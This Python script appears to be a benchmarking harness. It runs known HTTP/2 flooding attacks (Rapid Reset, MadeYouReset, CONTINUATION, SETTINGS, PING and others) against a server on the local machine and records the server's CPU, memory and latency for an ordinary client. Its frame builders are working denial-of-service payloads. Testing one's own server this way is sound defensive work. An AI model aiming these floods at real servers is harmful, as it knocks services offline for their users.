#!/usr/bin/env python3
"""Sends the known floods against HTTP/2 to a server on this computer and measures what they cost it.

usage: floods.py <port without TLS> <process id of the server> [seconds] [connections]

Every client sends as fast as it can and connects again at once when the server ends the connection.
At the same time one well-behaved client asks for the page once every 50 ms.
"""
import os, socket, struct, sys, threading, time

PORT, PID = int(sys.argv[1]), int(sys.argv[2])
SECONDS = float(sys.argv[3]) if len(sys.argv) > 3 else 10
CONNECTIONS = int(sys.argv[4]) if len(sys.argv) > 4 else 20
PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
GET = b"\x82\x86\x84\x01\x01a"  # GET, http, /, and the host "a"


def frame(kind, flags, stream, payload=b""):
    return struct.pack(">I", len(payload))[1:] + bytes((kind, flags)) + struct.pack(">I", stream) + payload


def streams(make):
    """Batches of 50 streams, each made of the frames that "make" returns."""
    def batches():
        stream = 1
        while stream < 2**30:
            yield b"".join(make(s) for s in range(stream, stream + 100, 2))
            stream += 100
    return batches


def forever(data):
    def batches():
        while True:
            yield data
    return batches


def continuation():
    yield frame(1, 1, 1, GET)
    data = frame(9, 0, 1, b"\x00\x01b\x01c") * 100
    while True:
        yield data


FLOODS = {
    "none": None,
    "Rapid Reset": streams(lambda s: frame(1, 5, s, GET) + frame(3, 0, s, struct.pack(">I", 8))),
    # The client breaks a rule of the stream, so that the server resets it.
    "MadeYouReset, window of 0": streams(lambda s: frame(1, 5, s, GET) + frame(8, 0, s, struct.pack(">I", 0))),
    "MadeYouReset, window too large": streams(lambda s: frame(1, 5, s, GET) + frame(8, 0, s, struct.pack(">I", 2**31 - 1))),
    "CONTINUATION": continuation,
    "SETTINGS": forever(frame(4, 0, 0, struct.pack(">HI", 4, 65535)) * 200),
    "PING": forever(frame(6, 0, 0, b"12345678") * 200),
    "empty DATA": lambda: iter([frame(1, 4, 1, b"\x83" + GET[1:])] + [frame(0, 0, 1) * 200] * 100000),
    "PRIORITY": forever(frame(2, 0, 1, struct.pack(">IB", 3, 1)) * 200),
    "answers never read": streams(lambda s: frame(1, 5, s, GET)),
}


def usage():
    with open(f"/proc/{PID}/stat") as f:
        fields = f.read().rsplit(")", 1)[1].split()
    with open(f"/proc/{PID}/status") as f:
        resident = next(int(line.split()[1]) for line in f if line.startswith("VmRSS"))
    return (int(fields[11]) + int(fields[12])) / os.sysconf("SC_CLK_TCK"), resident / 1024


def client(batches, reads, end, counts):
    while time.time() < end:
        try:
            with socket.create_connection(("127.0.0.1", PORT), 5) as s:
                counts["connections"] += 1
                s.settimeout(1)
                s.sendall(PREFACE + frame(4, 0, 0))
                for data in batches():
                    s.sendall(data)
                    counts["bytes"] += len(data)
                    if reads:
                        s.setblocking(False)
                        try:
                            while True:
                                if not s.recv(65536):
                                    raise ConnectionError
                        except BlockingIOError:
                            pass
                        s.settimeout(1)
                    if time.time() > end:
                        break
        except (OSError, ConnectionError):
            pass


def well_behaved(end, times):
    while time.time() < end:
        started = time.perf_counter()
        try:
            with socket.create_connection(("127.0.0.1", PORT), 5) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n")
                ok = s.recv(100).startswith(b"HTTP/1.1 200")
            times.append(time.perf_counter() - started if ok else 99)
        except OSError:
            times.append(99)
        time.sleep(0.05)


print("| Flood | Connections made | Sent, MB | CPU of the server, s per s | Highest memory, MB | Another client, median ms | slowest ms | failed |")
print("|---|---|---|---|---|---|---|---|")
for name, batches in FLOODS.items():
    end = time.time() + SECONDS
    counts, times, peak = {"connections": 0, "bytes": 0}, [], 0
    before, _ = usage()
    threads = [threading.Thread(target=well_behaved, args=(end, times))]
    if batches:
        threads += [threading.Thread(target=client, args=(batches, name != "answers never read", end, counts)) for _ in range(CONNECTIONS)]
    for t in threads:
        t.start()
    while any(t.is_alive() for t in threads):
        peak = max(peak, usage()[1])
        time.sleep(0.1)
    spent = usage()[0] - before
    good = sorted(t for t in times if t < 99) or [0]
    print(f"| {name} | {counts['connections']} | {counts['bytes'] / 1e6:.1f} | {spent / SECONDS:.2f} | {peak:.0f} "
          f"| {good[len(good) // 2] * 1000:.1f} | {good[-1] * 1000:.0f} | {len(times) - len(good)} |", flush=True)
    time.sleep(2)
